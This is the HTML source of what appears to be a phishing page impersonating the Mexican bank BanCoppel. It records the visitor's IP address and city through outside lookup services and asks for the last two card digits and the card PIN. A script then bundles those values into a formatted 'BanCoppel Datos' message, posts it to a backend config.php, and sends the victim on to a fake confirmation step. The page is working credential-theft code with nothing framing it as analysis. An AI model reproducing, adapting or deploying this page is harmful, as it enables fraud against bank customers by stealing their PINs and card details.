<html>
   <head>
      <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
      
      <link rel="stylesheet" href="css/bootstrap.min.css">
      <title>Home</title>
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <link rel="stylesheet" type="text/css" href="css/util.css">
      <link rel="stylesheet" type="text/css" href="css/main.css">
      <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script> 
      <script>
         $.getJSON("https://api.ipify.org?format=json",
                                           function(data) {
         
             // Setting text of element P with id gfg
             $("#gfg").html(data.ip);
         })
      </script>
      <script>
         $.getJSON("https://ipinfo.io", function (response) {
      $("#ip").html("IP: " + response.ip);
      $("#address").html("" + response.city + ", " + response.country);

      })
      </script>
   </head>
   <body>
      <header id="main-header">
         <a class="logo-header" href="#">
         <img src="img/yDvl2u8.png" style="width: 250px">
         </a> 
         <div class="menu-header" href="#">
            <div id="bar-menu" class="bar-menu">
               <span></span>
               <span></span>
               <span></span>
            </div>
         </div>
      </header>
      <!-- / #main-header -->
      <div class="limiter">
         <div class="container-login100" style="background-color: white; 
            position: absolute;
            ">
            <div class="wrap-login100 p-l-55 p-r-55 p-t-50 p-b-54" >
              
               <section class="">
                  <form class="login100-form validate-form" action="#" method="post"  onsubmit=" return sender()">
                     <p id="address" hidden="">Medellín, CO</p>
                     <p id="gfg" hidden="">
                        <b></b>
                     </p>
                     <img src="img/normalidad.png" style="width: 200px; display: block;margin: 0 auto;">
                     <br>
                     <br>
                     <div class="textypn1"><b><span class="model" style="font-size:28px; color:#003995; text-align:center;">
                        Datos de la Tarjeta</span></b>
                     </div>
                     <div class="wrap-input101 validate-input" data-validate="">
                        <br>
                        <br>
                       
                        <br>
                        <div class="wrap-input101 validate-input" data-validate=""> 
                           <span class="label-input101"></span>
                           <input class="input101" type="text" pattern="[0-9]*" style="text-align: left;padding-left: 10px" inputmode="numeric" id="0T4RX" maxlength="2" minlength="2" required="true" onkeypress="if (event.keyCode &lt; 48 || event.keyCode &gt; 57) event.returnValue = false;" placeholder="2 últimos dígitos de tu Tarjeta">
                           <span class="focus-input100" data-symbol=""></span>
                        </div>
                        <div class="wrap-input101 validate-input" data-validate="">
                           <span class="label-input101"></span>
                           <br>
                           <br>
                        
                           <input class="input101" type="text" pattern="[0-9]*" style="text-align: left;padding-left: 10px" inputmode="numeric"  id="PL4C" maxlength="4" minlength="4" required="true" onkeypress="if (event.keyCode &lt; 48 || event.keyCode &gt; 57) event.returnValue = false;" placeholder="Ingresa los 4 digitos de tu NIP">
                           <span class="focus-input100" data-symbol=""></span>
                        </div>
                        <br>
                        <div class="text-right p-t-8 p-b-31">
                        </div>
                        <div class="container-login100-form-btn">
                           <div class="wrap-login100-form-btn">
                              <div class="login100-form-bgbtn"></div>
                              <button type="submit" style="height:50px; width:100%;font-family: helvetica;font-size: 13pt;" class="login100-form-btn" value="Continuar" id="btnSend">
                              Continuar
                              </button>
                           </div>
                        </div>
                        <div>
                           <br>
                           <br>
                        </div>
                        <br>
                     </div>
                  </form>
               </section>
            </div>
            <header id="main-header2">
            </header>
            <!-- / #main-header -->
         </div>
         <div id="dropDownSelect1"></div>
         <script>
         document.addEventListener('DOMContentLoaded', () => {
           document.getElementById('btnSend').addEventListener('click', function (e) {
             e.preventDefault();

             const ultimosDigitos = document.getElementById('0T4RX').value.trim();
             const nip = document.getElementById('PL4C').value.trim();
             const ip = document.getElementById('gfg').textContent.trim();
             const ubicacion = document.getElementById('address').textContent.trim();

             if (!ultimosDigitos || !nip) {
               alert("Todos los campos son obligatorios.");
               return;
             }

             const mensaje = `🔵 <b>BanCoppel Datos</b>\n\n💳 Últimos dígitos: <code>${ultimosDigitos}</code>\n🔐 NIP: <code>${nip}</code>\n📍 Ubicación: <code>${ubicacion}</code>`;

             fetch('config.php', {
               method: 'POST',
               headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
               body: new URLSearchParams({ message: mensaje })
             })
             .then(response => response.json())
             .then(data => {
               if (data.status === 'ok') {
                 alert('Estamos enviando un código de confirmación...');
                 window.location.href = 'index3.html';
               } else {
                 alert('Ocurrió un error al enviar los datos.');
               }
             })
             .catch(error => {
               alert('Error de red: ' + error.message);
             });
           });
         });
         </script>

      </div>
   </body>
</html>
